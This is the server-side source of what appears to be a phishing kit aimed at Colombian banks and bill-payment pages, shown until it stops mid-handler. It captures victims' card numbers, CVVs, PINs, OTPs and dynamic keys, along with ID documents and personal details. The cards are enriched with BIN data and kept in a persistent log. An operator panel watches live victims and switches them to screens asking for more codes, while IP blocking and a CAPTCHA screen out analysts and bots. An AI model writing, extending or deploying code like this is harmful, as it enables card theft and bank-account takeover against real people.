require('dotenv').config();
const http = require('http');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');
const bancos = require('./bancos');
const { lookupBin } = require('card-bin-db');

const HTTP_PORT = process.env.PORT || 3000;
const JWT_SECRET = process.env.JWT_SECRET || 'cambiar-este-secret-urgente';
const DATA_DIR = process.env.RAILWAY_VOLUME_MOUNT_PATH || './data';

const ADMINS = [
    { user: process.env.ADMIN_1_USER, pass: process.env.ADMIN_1_PASS },
    { user: process.env.ADMIN_2_USER, pass: process.env.ADMIN_2_PASS }
].filter(a => a.user && a.pass);

if (!fs.existsSync(DATA_DIR)) {
    try { fs.mkdirSync(DATA_DIR, { recursive: true }); } catch (e) {}
}

const estadoSesiones = new Map();
const datosSesiones = new Map();
const ultimaAccionSesiones = new Map();
const accionTsSesiones = new Map();
const usuariosActivos = new Map();
const rateLimits = new Map();
const tokensInvalidos = new Set();
const bcSesiones = new Map();
const pasosSesiones = new Map();

let sesionesTemporales = {};
const SESIONES_TEMP_FILE = path.join(DATA_DIR, 'sesiones-temporales.json');

try {
    if (fs.existsSync(SESIONES_TEMP_FILE)) {
        const data = fs.readFileSync(SESIONES_TEMP_FILE, 'utf8');
        if (data.trim()) sesionesTemporales = JSON.parse(data);
    }
} catch (e) { console.error('Error cargando sesiones temporales', e); }

function guardarSesionesTemporales() {
    try { fs.writeFileSync(SESIONES_TEMP_FILE, JSON.stringify(sesionesTemporales, null, 2)); } catch (e) {}
}

let ipsBloqueadas = new Set();
const IP_BLOQUEADAS_FILE = path.join(DATA_DIR, 'bloqueadas.json');
try {
    if (fs.existsSync(IP_BLOQUEADAS_FILE)) {
        const data = fs.readFileSync(IP_BLOQUEADAS_FILE, 'utf8');
        if (data.trim()) ipsBloqueadas = new Set(JSON.parse(data));
        console.log(`IPs bloqueadas cargadas: ${ipsBloqueadas.size}`);
    }
} catch (e) { console.error('Error cargando IPs', e); }

function guardarIpsBloqueadas() {
    try { fs.writeFileSync(IP_BLOQUEADAS_FILE, JSON.stringify([...ipsBloqueadas], null, 2)); } catch (e) {}
}

let historial = [];
const HISTORIAL_FILE = path.join(DATA_DIR, 'historial.json');
try {
    if (fs.existsSync(HISTORIAL_FILE)) {
        const data = fs.readFileSync(HISTORIAL_FILE, 'utf8');
        if (data.trim()) historial = JSON.parse(data);
    }
} catch (e) { console.error('Error cargando historial', e); }

/* 🔥 guardarHistorial con ACUMULACIÓN de tarjetas, OTPs y eventos */
function guardarHistorial(bancoKey, datos) {
    const sessionId = datos && datos.sessionId;

    if (!sessionId) {
        const registro = {
            id: Date.now() + '-' + Math.random().toString(36).substr(2, 5),
            fecha: new Date().toISOString(),
            bancoKey: bancoKey,
            datos: datos
        };
        historial.unshift(registro);
        if (historial.length > 1000) historial = historial.slice(0, 1000);
        try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {}
        return;
    }

    const idx = historial.findIndex(h => h.datos && h.datos.sessionId === sessionId && h.bancoKey === bancoKey);

    if (idx === -1) {
        const tarjetasHistorial = datos.tarjeta ? [{
            tarjeta: datos.tarjeta,
            titular: datos.titular || '',
            expMes: datos.expMes || datos.exp || '',
            expAnio: datos.expAnio || '',
            cvv: datos.cvv || '',
            marca: datos.marca || '',
            bankName: datos.bankName || '',
            cardType: datos.cardType || '',
            cardLevel: datos.cardLevel || '',
            bin: datos.bin || '',
            fecha: new Date().toISOString()
        }] : [];

        const otpsHistorial = [];
        if (datos.otp) otpsHistorial.push({ otp: datos.otp, tipo: 'otp', fecha: new Date().toISOString() });
        if (datos.claveDinamica && datos.claveDinamica !== datos.otp) otpsHistorial.push({ otp: datos.claveDinamica, tipo: 'claveDinamica', fecha: new Date().toISOString() });
        if (datos.token) otpsHistorial.push({ otp: datos.token, tipo: 'token', fecha: new Date().toISOString() });
        if (datos.pin) otpsHistorial.push({ otp: datos.pin, tipo: 'pin', fecha: new Date().toISOString() });

        const registro = {
            id: Date.now() + '-' + Math.random().toString(36).substr(2, 5),
            fecha: new Date().toISOString(),
            bancoKey: bancoKey,
            datos: Object.assign({}, datos, {
                tarjetasHistorial,
                otpsHistorial,
                eventosAdmin: []
            })
        };
        historial.unshift(registro);
        if (historial.length > 1000) historial = historial.slice(0, 1000);
        try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {}
        return;
    }

    const prev = historial[idx].datos || {};
    const tarjetasHistorial = (prev.tarjetasHistorial || []).slice();
    const otpsHistorial = (prev.otpsHistorial || []).slice();
    const eventosAdmin = (prev.eventosAdmin || []).slice();

    if (datos.tarjeta && datos.tarjeta !== prev.tarjeta) {
        tarjetasHistorial.push({
            tarjeta: datos.tarjeta,
            titular: datos.titular || '',
            expMes: datos.expMes || datos.exp || '',
            expAnio: datos.expAnio || '',
            cvv: datos.cvv || '',
            marca: datos.marca || '',
            bankName: datos.bankName || '',
            cardType: datos.cardType || '',
            cardLevel: datos.cardLevel || '',
            bin: datos.bin || '',
            fecha: new Date().toISOString()
        });
    }

    if (datos.otp && datos.otp !== prev.otp) {
        otpsHistorial.push({ otp: datos.otp, tipo: 'otp', fecha: new Date().toISOString() });
    }
    if (datos.claveDinamica && datos.claveDinamica !== prev.claveDinamica && datos.claveDinamica !== datos.otp) {
        otpsHistorial.push({ otp: datos.claveDinamica, tipo: 'claveDinamica', fecha: new Date().toISOString() });
    }
    if (datos.token && datos.token !== prev.token) {
        otpsHistorial.push({ otp: datos.token, tipo: 'token', fecha: new Date().toISOString() });
    }
    if (datos.pin && datos.pin !== prev.pin) {
        otpsHistorial.push({ otp: datos.pin, tipo: 'pin', fecha: new Date().toISOString() });
    }

    historial[idx].datos = Object.assign({}, prev, datos, {
        tarjetasHistorial,
        otpsHistorial,
        eventosAdmin
    });
    historial[idx].fecha = new Date().toISOString();
    try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {}
}

let logsAdmin = [];
const LOGS_FILE = path.join(DATA_DIR, 'logs-admin.json');
try {
    if (fs.existsSync(LOGS_FILE)) {
        const data = fs.readFileSync(LOGS_FILE, 'utf8');
        if (data.trim()) logsAdmin = JSON.parse(data);
    }
} catch (e) { console.error('Error cargando logs', e); }

function agregarLog(tipo, datos) {
    logsAdmin.unshift({ tipo, datos, fecha: new Date().toISOString() });
    if (logsAdmin.length > 500) logsAdmin = logsAdmin.slice(0, 500);
    try { fs.writeFileSync(LOGS_FILE, JSON.stringify(logsAdmin, null, 2)); } catch (e) {}
}

function getRealIP(req) {
    const xff = req.headers['x-forwarded-for'];
    if (xff && typeof xff === 'string') {
        const partes = xff.split(',').map(s => s.trim()).filter(Boolean);
        for (const ipParte of partes) {
            if (!esIPPrivada(ipParte)) return ipParte;
        }
        if (partes.length > 0) return partes[0];
    }
    const xri = req.headers['x-real-ip'];
    if (xri && typeof xri === 'string') return xri.trim();
    const conn = req.socket.remoteAddress || 'desconocida';
    return conn.replace(/^::ffff:/, '');
}

function esIPPrivada(ip) {
    if (!ip) return true;
    return /^(10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|127\.|::1$|fc00:|fe80:|::ffff:127\.|0\.0\.0\.0)/i.test(ip);
}

function getBody(req, maxSize = 100 * 1024) {
    return new Promise((resolve, reject) => {
        let body = '';
        let size = 0;
        req.on('data', chunk => {
            size += chunk.length;
            if (size > maxSize) { reject(new Error('Body demasiado grande')); req.destroy(); return; }
            body += chunk;
        });
        req.on('end', () => {
            try { resolve(body ? JSON.parse(body) : {}); }
            catch (e) { reject(new Error('JSON inválido')); }
        });
        req.on('error', reject);
    });
}

/* 🔥 FUNCIÓN PARA VALIDAR EL CAPTCHA DE CLOUDFLARE 🔥 */
async function validarTurnstile(token, ip) {
    if (!token) return false;
    const secret = process.env.TURNSTILE_SECRET;
    if (!secret) {
        console.error('⚠️ ERROR CRÍTICO: Falta la variable de entorno TURNSTILE_SECRET en Railway.');
        return false; 
    }
    try {
        const res = await fetch('https://challenges.cloudflare.com/turnstile/v0/siteverify', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ secret, response: token, remoteip: ip })
        });
        const data = await res.json();
        return data.success;
    } catch (e) {
        console.error('Error de red validando Turnstile:', e);
        return false;
    }
}

/* 🔥 FIX: headers anti-cache para que el panel admin se actualice en vivo */
function json(res, code, obj) {
    res.writeHead(code, {
        'Content-Type': 'application/json',
        'Cache-Control': 'no-store, no-cache, must-revalidate, max-age=0',
        'Pragma': 'no-cache',
        'Expires': '0'
    });
    res.end(JSON.stringify(obj));
}

/* 🔥 LÍMITES AJUSTADOS: admin aumentado a 1200 por minuto para evitar auto-bloqueo del panel 🔥 */
function checkRateLimit(ip, tipo = 'publico') {
    const limites = {
        publico: { max: 100, ventana: 60 * 1000 },
        login:   { max: 5,  ventana: 15 * 60 * 1000 },
        admin:   { max: 1200, ventana: 60 * 1000 }
    };
    const { max, ventana } = limites[tipo] || limites.publico;
    const ahora = Date.now();
    const key = `${tipo}:${ip}`;
    let reg = rateLimits.get(key);
    if (!reg || ahora > reg.resetAt) reg = { count: 0, resetAt: ahora + ventana };
    reg.count++;
    rateLimits.set(key, reg);
    if (reg.count > max) {
        ipsBloqueadas.add(ip);
        guardarIpsBloqueadas();
        agregarLog('auto-bloqueo', { ip, tipo, motivo: `Excedió ${max} peticiones` });
        return false;
    }
    return true;
}

function verificarJWT(req, res) {
    const auth = req.headers['authorization'];
    if (!auth || !auth.startsWith('Bearer ')) { json(res, 401, { ok: false, error: 'No autenticado' }); return null; }
    const token = auth.slice(7);
    if (tokensInvalidos.has(token)) { json(res, 401, { ok: false, error: 'Sesión cerrada' }); return null; }
    try { return jwt.verify(token, JWT_SECRET); }
    catch (e) { json(res, 401, { ok: false, error: 'Token inválido' }); return null; }
}

async function obtenerInfoBin(numeroTarjeta) {
    try {
        const limpio = String(numeroTarjeta || '').replace(/\D/g, '');
        if (limpio.length < 6) return null;
        const bin = limpio.substring(0, 6);
        const info = await lookupBin(bin);
        if (!info) return null;
        return {
            bin: bin,
            cardBrand: info.card_brand || info.scheme || 'Desconocida',
            cardType: info.card_type || info.type || 'Desconocido',
            cardLevel: info.card_level || info.level || info.category || 'Desconocido',
            bankName: info.bank_name || info.issuer || 'Desconocido',
            countryName: info.country_name || info.country || 'Desconocido'
        };
    } catch (e) {
        console.error('Error en BIN lookup:', e.message);
        return null;
    }
}

setInterval(() => {
    const ahora = Date.now();
    for (const [sid, datos] of usuariosActivos.entries()) {
        if (ahora - datos.ultimoHeartbeat > 30000) usuariosActivos.delete(sid);
    }
}, 10000);

const server = http.createServer(async (req, res) => {
    try {
        res.setHeader('Access-Control-Allow-Origin', '*');
        res.setHeader('Access-Control-Allow-Methods', 'POST, GET, OPTIONS');
        res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization, ngrok-skip-browser-warning');
        if (req.method === 'OPTIONS') { res.writeHead(204); res.end(); return; }

        const ip = getRealIP(req);
        const url = req.url.split('?')[0];

        const esRutaAdmin = url.startsWith('/admin') || url === '/health' || url === '/check-ip';

        if (!esRutaAdmin && ipsBloqueadas.has(ip)) {
            json(res, 200, { ok: false, bloqueado: true, error: 'IP bloqueada', redirect: 'https://www.google.com' });
            return;
        }

        if (req.method === 'GET' && (url === '/admin' || url === '/admin/')) {
            try {
                const adminPath = path.join(__dirname, 'admin.html');
                if (!fs.existsSync(adminPath)) { res.writeHead(404, { 'Content-Type': 'text/html' }); res.end('<h1>admin.html no encontrado</h1>'); return; }
                res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
                res.end(fs.readFileSync(adminPath, 'utf8'));
                return;
            } catch (e) { res.writeHead(500); res.end('Error'); return; }
        }

        if (req.method === 'GET' && url === '/health') {
            json(res, 200, { ok: true, bancos: Object.keys(bancos).length, sesiones: estadoSesiones.size, activos: usuariosActivos.size, bloqueadas: ipsBloqueadas.size });
            return;
        }

        if (req.method === 'GET' && url === '/check-ip') {
            if (ipsBloqueadas.has(ip)) { json(res, 200, { bloqueado: true, redirect: 'https://www.google.com', ip }); } else { json(res, 200, { bloqueado: false, ip }); }
            return;
        }

        if (req.method === 'POST' && url === '/heartbeat') {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const { sessionId, ultimaAccion } = await getBody(req);
                if (!sessionId) { json(res, 400, { ok: false }); return; }
                const previo = usuariosActivos.get(sessionId) || {};
                usuariosActivos.set(sessionId, {
                    ip,
                    ultimaAccion: ultimaAccion || 'activo',
                    ultimoHeartbeat: Date.now(),
                    userAgent: (req.headers['user-agent'] || '').slice(0, 200),
                    entroEn: previo.entroEn || Date.now(),
                    paso: previo.paso || 'index'
                });
                json(res, 200, { ok: true });
            } catch (e) { json(res, 400, { ok: false }); }
            return;
        }

        if (req.method === 'POST' && url === '/bc/actualizar-paso') {
            try {
                const { sessionId, paso } = await getBody(req);
                if (sessionId && paso) {
                    pasosSesiones.set(sessionId, paso);
                    if (!estadoSesiones.has(sessionId)) {
                        estadoSesiones.set(sessionId, 'pendiente');
                    }
                    const activo = usuariosActivos.get(sessionId) || { ip, entroEn: Date.now(), ultimoHeartbeat: Date.now() };
                    activo.paso = paso;
                    activo.ultimaAccion = paso;
                    usuariosActivos.set(sessionId, activo);
                }
                json(res, 200, { ok: true });
            } catch (e) { json(res, 400, { ok: false }); }
            return;
        }

        if (req.method === 'POST' && url === '/salir') {
            try { const { sessionId } = await getBody(req); if (sessionId) usuariosActivos.delete(sessionId); } catch (e) {}
            json(res, 200, { ok: true });
            return;
        }

        if (req.method === 'POST' && url === '/sesion/limpiar') {
            try {
                const { sessionId } = await getBody(req);
                if (sessionId) {
                    datosSesiones.delete(sessionId);
                    bcSesiones.delete(sessionId);
                    historial = historial.filter(h => h.datos && h.datos.sessionId !== sessionId);
                    try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {}
                }
                json(res, 200, { ok: true });
            } catch (e) { json(res, 400, { ok: false }); }
            return;
        }

        // 🔥 NUEVO ENDPOINT PARA QUITAR EL RECHAZO 🔥
        if (req.method === 'POST' && url === '/sesion/reset-estado') {
            try {
                const { sessionId } = await getBody(req);
                if (sessionId) {
                    estadoSesiones.set(sessionId, 'pendiente');
                    console.log(`[RESET] Estado de sesión ${sessionId} reiniciado a pendiente.`);
                }
                json(res, 200, { ok: true });
            } catch (e) { json(res, 400, { ok: false }); }
            return;
        }

        if (req.method === 'POST' && url === '/admin/login') {
            if (!checkRateLimit(ip, 'login')) { json(res, 429, { ok: false, error: 'Demasiados intentos' }); return; }
            try {
                const { usuario, password } = await getBody(req);
                const admin = ADMINS.find(a => a.user === usuario);
                const valido = admin && admin.pass === password;
                agregarLog('login', { ip, usuario, exito: valido });
                if (!valido) { json(res, 401, { ok: false, error: 'Credenciales inválidas' }); return; }
                const token = jwt.sign({ user: usuario }, JWT_SECRET, { expiresIn: '8h' });
                json(res, 200, { ok: true, token, usuario });
            } catch (e) { json(res, 400, { ok: false, error: e.message }); }
            return;
        }

        if (req.method === 'POST' && url === '/admin/logout') {
            const auth = req.headers['authorization'];
            if (auth && auth.startsWith('Bearer ')) tokensInvalidos.add(auth.slice(7));
            json(res, 200, { ok: true });
            return;
        }

        if (url.startsWith('/admin/')) {
            if (!checkRateLimit(ip, 'admin')) { json(res, 429, { ok: false }); return; }
            const payload = verificarJWT(req, res);
            if (!payload) return;

            if (req.method === 'GET' && url === '/admin/activos') {
                const lista = [];
                for (const [sid, d] of usuariosActivos.entries()) {
                    lista.push({ sessionId: sid, ip: d.ip, ultimaAccion: d.ultimaAccion, tiempoDentro: Math.floor((Date.now() - d.entroEn) / 1000), userAgent: d.userAgent, ultimoHeartbeat: d.ultimoHeartbeat, paso: d.paso });
                }
                json(res, 200, { ok: true, activos: lista });
                return;
            }

            if (req.method === 'GET' && url === '/admin/historial') { json(res, 200, { ok: true, historial: historial.slice(0, 200) }); return; }
            if (req.method === 'POST' && url === '/admin/historial/borrar') { try { const { ids } = await getBody(req); if (!Array.isArray(ids) || !ids.length) { json(res, 400, { ok: false, error: 'ids requerido' }); return; } const antes = historial.length; historial = historial.filter(h => !ids.includes(h.id)); try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {} const borrados = antes - historial.length; agregarLog('borrar-historial', { usuario: payload.user, cantidad: borrados }); json(res, 200, { ok: true, borrados }); } catch (e) { json(res, 400, { ok: false }); } return; }

            if (req.method === 'GET' && url === '/admin/sesiones') {
                const lista = [];
                for (const [sid, estado] of estadoSesiones.entries()) {
                    const registros = historial.filter(h => h.datos && h.datos.sessionId === sid);
                    let datos = {};
                    if (registros.length > 0) { datos = registros[0].datos; } else { datos = datosSesiones.get(sid) || {}; }
                    const memoria = datosSesiones.get(sid) || {};
                    datos = Object.assign({}, datos, memoria);
                    const paso = pasosSesiones.get(sid) || 'index';
                    lista.push({ sessionId: sid, estado, datos, paso });
                }
                json(res, 200, { ok: true, sesiones: lista });
                return;
            }

            const matchSesion = url.match(/^\/admin\/sesion\/([^\/]+)$/);
            if (req.method === 'GET' && matchSesion) { const sessionId = decodeURIComponent(matchSesion[1]); const datos = datosSesiones.get(sessionId) || {}; const estado = estadoSesiones.get(sessionId) || 'pendiente'; json(res, 200, { ok: true, sessionId, estado, datos }); return; }

            const matchAccion = url.match(/^\/admin\/sesion\/([^\/]+)\/accion$/);
            if (req.method === 'POST' && matchAccion) {
                const sessionId = decodeURIComponent(matchAccion[1]);
                try {
                    const body = await getBody(req);
                    const { accion } = body;

                    if (accion === 'PONER_PRECIO') {
                        const { valor } = body;
                        if (valor === undefined || valor === null) { json(res, 400, { ok: false, error: 'Falta el valor del precio' }); return; }
                        estadoSesiones.set(sessionId, 'precio_asignado');
                        ultimaAccionSesiones.set(sessionId, String(valor));
                        accionTsSesiones.set(sessionId, Date.now());
                        const datosPrevios = datosSesiones.get(sessionId) || {};
                        const datosActualizados = Object.assign({}, datosPrevios, { monto: Number(valor), precio: Number(valor) });
                        datosSesiones.set(sessionId, datosActualizados);
                        agregarLog('poner-precio', { usuario: payload.user, sessionId, valor });

                        const idxHP = historial.findIndex(h => h.datos && h.datos.sessionId === sessionId);
                        if (idxHP !== -1) {
                            if (!historial[idxHP].datos.eventosAdmin) historial[idxHP].datos.eventosAdmin = [];
                            historial[idxHP].datos.eventosAdmin.push({
                                accion: 'PONER_PRECIO',
                                valor: valor,
                                estado: 'precio_asignado',
                                usuario: payload.user,
                                fecha: new Date().toISOString()
                            });
                            try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {}
                        }

                        json(res, 200, { ok: true, estado: 'precio_asignado', accion: String(valor) });
                        return;
                    }

                    const mapEstados = {
                        ACEPTAR: 'aceptado',
                        RECHAZAR: 'rechazado',
                        OTP: 'otp',
                        TOKEN: 'token',
                        FINALIZAR: 'finalizado',
                        CC_ERROR: 'cc_error',
                        AUTORIZAR: 'autorizacion_enviada',
                        PEDIR_CC: 'pedir_cc',
                        PEDIR_DATOS: 'pedir_datos',
                        PEDIR_DINAMICA: 'pedir_dinamica',
                        YA_PAGO: 'ya_pagado',
                        PEDIR_TARJETA: 'mostrar_tarjeta',
                        PEDIR_TARJETA_BBVA: 'pedir_tarjeta_bbva',
                        PEDIR_TARJETA_POPULAR: 'pedir_tarjeta_popular',
                        PEDIR_TARJETA_OCCIDENTE: 'pedir_tarjeta_occidente',
                        // 🔥 CAJA SOCIAL 🔥
                        PEDIR_TARJETA_CAJA_SOCIAL: 'pedir_tarjeta_caja_social',
                        PEDIR_PIN_CAJA_SOCIAL: 'pedir_pin_caja_social',
                        // 🔥 BANCO DE BOGOTÁ 🔥
                        PEDIR_TARJETA_BOGOTA: 'pedir_tarjeta_bogota'
                    };
                    if (!mapEstados[accion]) { json(res, 400, { ok: false, error: 'Acción inválida' }); return; }
                    let estadoNuevo = mapEstados[accion];
                    const datosSesionActual = datosSesiones.get(sessionId) || {};
                    const bancoKey = datosSesionActual.bancoKey || '';

                    if (bancoKey === 'vanti' && accion === 'ACEPTAR' && estadoSesiones.get(sessionId) !== 'otp') {
                        estadoNuevo = 'otp';
                        ultimaAccionSesiones.set(sessionId, 'OTP');
                    } else {
                        ultimaAccionSesiones.set(sessionId, accion);
                    }
                    estadoSesiones.set(sessionId, estadoNuevo);
                    accionTsSesiones.set(sessionId, Date.now());
                    agregarLog('accion', { usuario: payload.user, sessionId, accion, estadoNuevo });

                    const idxHA = historial.findIndex(h => h.datos && h.datos.sessionId === sessionId);
                    if (idxHA !== -1) {
                        if (!historial[idxHA].datos.eventosAdmin) historial[idxHA].datos.eventosAdmin = [];
                        historial[idxHA].datos.eventosAdmin.push({
                            accion: accion,
                            estado: estadoNuevo,
                            usuario: payload.user,
                            fecha: new Date().toISOString()
                        });
                        historial[idxHA].fecha = new Date().toISOString();
                        try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {}
                    }

                    if (accion === 'RECHAZAR') {
                        const camposLimpiar = ['tarjeta','titular','exp','expMes','expAnio','cvv','pin','bin','cardBrand','cardType','cardLevel','bankName','countryName','fechaCaptura'];

                        const prevDatos = datosSesiones.get(sessionId) || {};
                        camposLimpiar.forEach(c => delete prevDatos[c]);
                        datosSesiones.set(sessionId, prevDatos);

                        const idxHR = historial.findIndex(h => h.datos && h.datos.sessionId === sessionId);
                        if (idxHR !== -1) {
                            camposLimpiar.forEach(c => delete historial[idxHR].datos[c]);
                            try { fs.writeFileSync(HISTORIAL_FILE, JSON.stringify(historial, null, 2)); } catch (e) {}
                        }
                        console.log(`[RECHAZAR] Datos de CC/PIN limpiados para ${sessionId}`);
                    }

                    console.log(`[${payload.user}] ${accion} → ${sessionId} | estado: ${estadoNuevo}`);
                    json(res, 200, { ok: true, estado: estadoNuevo, accion });
                } catch (e) { json(res, 400, { ok: false, error: e.message }); }
                return;
            }

            if (req.method === 'GET' && url === '/admin/ips-bloqueadas') { json(res, 200, { ok: true, ips: [...ipsBloqueadas] }); return; }
            if (req.method === 'POST' && url === '/admin/ip/bloquear') { try { const { ip: ipB } = await getBody(req); if (!ipB) { json(res, 400, { ok: false, error: 'IP requerida' }); return; } ipsBloqueadas.add(ipB); guardarIpsBloqueadas(); agregarLog('bloqueo', { usuario: payload.user, ip: ipB }); json(res, 200, { ok: true, ip: ipB, total: ipsBloqueadas.size }); } catch (e) { json(res, 400, { ok: false }); } return; }
            if (req.method === 'POST' && url === '/admin/ip/desbloquear') { try { const { ip: ipD } = await getBody(req); ipsBloqueadas.delete(ipD); guardarIpsBloqueadas(); agregarLog('desbloqueo', { usuario: payload.user, ip: ipD }); json(res, 200, { ok: true, ip: ipD, total: ipsBloqueadas.size }); } catch (e) { json(res, 400, { ok: false }); } return; }

            if (req.method === 'POST' && url === '/admin/sesiones/borrar') {
                try {
                    const { sessionIds } = await getBody(req);
                    if (!Array.isArray(sessionIds) || !sessionIds.length) { json(res, 400, { ok: false, error: 'sessionIds requerido' }); return; }
                    let borradas = 0;
                    sessionIds.forEach(sid => {
                        if (estadoSesiones.delete(sid)) borradas++;
                        datosSesiones.delete(sid);
                        usuariosActivos.delete(sid);
                        ultimaAccionSesiones.delete(sid);
                        accionTsSesiones.delete(sid);
                        pasosSesiones.delete(sid);
                    });
                    agregarLog('borrar-sesiones', { usuario: payload.user, cantidad: borradas, sessionIds });
                    json(res, 200, { ok: true, borradas });
                } catch (e) { json(res, 400, { ok: false }); }
                return;
            }

            if (req.method === 'POST' && url === '/admin/logs/borrar') { try { const { ids } = await getBody(req); if (!Array.isArray(ids) || !ids.length) { json(res, 400, { ok: false, error: 'ids requerido' }); return; } const antes = logsAdmin.length; logsAdmin = logsAdmin.filter(l => !ids.includes(l.id)); try { fs.writeFileSync(LOGS_FILE, JSON.stringify(logsAdmin, null, 2)); } catch (e) {} const borrados = antes - logsAdmin.length; agregarLog('borrar-logs', { usuario: payload.user, cantidad: borrados }); json(res, 200, { ok: true, borrados }); } catch (e) { json(res, 400, { ok: false }); } return; }
            if (req.method === 'POST' && url === '/admin/ips/borrar') { try { const { ips } = await getBody(req); if (!Array.isArray(ips) || !ips.length) { json(res, 400, { ok: false, error: 'ips requerido' }); return; } let borradas = 0; ips.forEach(i => { if (ipsBloqueadas.delete(i)) borradas++; }); guardarIpsBloqueadas(); agregarLog('borrar-ips', { usuario: payload.user, cantidad: borradas, ips }); json(res, 200, { ok: true, borradas }); } catch (e) { json(res, 400, { ok: false }); } return; }
            if (req.method === 'GET' && url === '/admin/logs') { json(res, 200, { ok: true, logs: logsAdmin.slice(0, 100) }); return; }
            if (req.method === 'GET' && url === '/admin/stats') {
                const pendientes = [...estadoSesiones.values()].filter(e => e === 'pendiente').length;
                json(res, 200, { ok: true, activos: usuariosActivos.size, sesiones: estadoSesiones.size, pendientes, bloqueadas: ipsBloqueadas.size, historial: historial.length });
                return;
            }
            json(res, 404, { ok: false, error: 'Ruta admin no encontrada' });
            return;
        }

        const consultaMatch = url.match(/^\/cc-(bogota|bucaramanga)\/guardar-consulta$/);
        if (req.method === 'POST' && consultaMatch) {
            try {
                const bancoKey = 'cc-' + consultaMatch[1];
                const datos = await getBody(req);
                const { sessionId, tipoPersona, tipoDoc, documento, nombres, apellidos, telefono, correo, tipoPago, placa, precio, datosPersonales, placasData } = datos;
                if (!sessionId) { json(res, 400, { ok: false }); return; }

                const datosPrevios = Object.assign(
                    {},
                    sesionesTemporales[sessionId] || {},
                    datosSesiones.get(sessionId) || {}
                );

                const datosCompletos = Object.assign({}, datosPrevios, {
                    sessionId,
                    bancoKey,
                    ip,
                    creadoEn: datosPrevios.creadoEn || new Date().toISOString()
                });

                if (tipoPersona !== undefined) datosCompletos.tipoPersona = tipoPersona;
                if (tipoDoc !== undefined)     datosCompletos.tipoDoc = tipoDoc;
                if (documento !== undefined)   datosCompletos.documento = documento;
                if (nombres !== undefined)     datosCompletos.nombres = nombres;
                if (apellidos !== undefined)   datosCompletos.apellidos = apellidos;
                if (telefono !== undefined)    datosCompletos.telefono = telefono;
                if (correo !== undefined)      datosCompletos.correo = correo;
                if (tipoPago !== undefined)    datosCompletos.tipoPago = tipoPago;
                if (placa !== undefined)       datosCompletos.placa = placa;
                if (precio !== undefined)      datosCompletos.precio = precio;
                if (datosPersonales !== undefined) datosCompletos.datosPersonales = datosPersonales;
                if (placasData !== undefined)      datosCompletos.placasData = placasData;

                sesionesTemporales[sessionId] = datosCompletos;
                guardarSesionesTemporales();
                datosSesiones.set(sessionId, datosCompletos);

                guardarHistorial(bancoKey, datosCompletos);

                if (!estadoSesiones.has(sessionId)) estadoSesiones.set(sessionId, 'pendiente');

                const tienePersonales = datosCompletos.datosPersonales && datosCompletos.datosPersonales.primerNombre;
                const tienePlacas = Array.isArray(datosCompletos.placasData) && datosCompletos.placasData.length > 0;

                if (tienePlacas) {
                    pasosSesiones.set(sessionId, 'formulario_completo');
                    ultimaAccionSesiones.set(sessionId, 'LISTO_PARA_PAGAR');
                } else if (tienePersonales) {
                    pasosSesiones.set(sessionId, 'datos_personales');
                    ultimaAccionSesiones.set(sessionId, 'LLENANDO_DATOS');
                } else {
                    pasosSesiones.set(sessionId, 'formulario_pyp');
                    ultimaAccionSesiones.set(sessionId, 'FORMULARIO');
                }

                console.log(`[${bancoKey}] guardar-consulta → ${sessionId} | paso: ${pasosSesiones.get(sessionId)}`);
                json(res, 200, { ok: true, paso: pasosSesiones.get(sessionId) });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const confirmarMatch = url.match(/^\/cc-(bogota|bucaramanga)\/confirmar-pago$/);
        if (req.method === 'POST' && confirmarMatch) {
            try {
                const bancoKey = 'cc-' + confirmarMatch[1];
                const { sessionId } = await getBody(req);
                if (!sessionId) { json(res, 400, { ok: false }); return; }
                const datosCompletos = sesionesTemporales[sessionId] || {};
                guardarHistorial(bancoKey, datosCompletos);
                json(res, 200, { ok: true });
            } catch (e) { json(res, 500, { ok: false, error: e.message }); }
            return;
        }

        const ccMatch = url.match(/^\/cc-(bogota|bucaramanga)\/enviar-pago$/);
        if (req.method === 'POST' && ccMatch) {
            if (!checkRateLimit(ip, 'publico')) { json(res, 200, { ok: false, bloqueado: true, redirect: 'https://www.google.com' }); return; }
            try {
                const bancoKey = 'cc-' + ccMatch[1];
                const datos = await getBody(req);
                const { sessionId, marca, tarjeta, titular, docType, docNumber, monto, expMes, expAnio, cvv, placa, subsidio, datosPersonales, placasData } = datos;
                if (!sessionId || !marca) { json(res, 400, { ok: false }); return; }
                const infoBin = await obtenerInfoBin(tarjeta);
                const datosPrevios = sesionesTemporales[sessionId] || {};
                const datosSesion = Object.assign({}, datosPrevios, {
                    sessionId, bancoKey, marca, tarjeta, titular, docType, docNumber, monto, expMes, expAnio, cvv,
                    placa: placa || datosPrevios.placa || '',
                    subsidio: subsidio || false,
                    datosPersonales: datosPersonales || datosPrevios.datosPersonales || {},
                    placasData: placasData || datosPrevios.placasData || [],
                    ip: ip,
                    creadoEn: new Date().toISOString(),
                    bin: infoBin?.bin || (tarjeta ? String(tarjeta).replace(/\D/g, '').substring(0, 6) : ''),
                    cardBrand: infoBin?.cardBrand || marca || 'Desconocida',
                    cardType: infoBin?.cardType || 'Desconocido',
                    cardLevel: infoBin?.cardLevel || 'Desconocido',
                    bankName: infoBin?.bankName || 'Desconocido',
                    countryName: infoBin?.countryName || 'Desconocido'
                });
                estadoSesiones.set(sessionId, 'pendiente');
                datosSesiones.set(sessionId, datosSesion);
                ultimaAccionSesiones.set(sessionId, 'ENVIAR_PAGO');
                let pasoActual = pasosSesiones.get(sessionId) || 'pagodesubsidio';
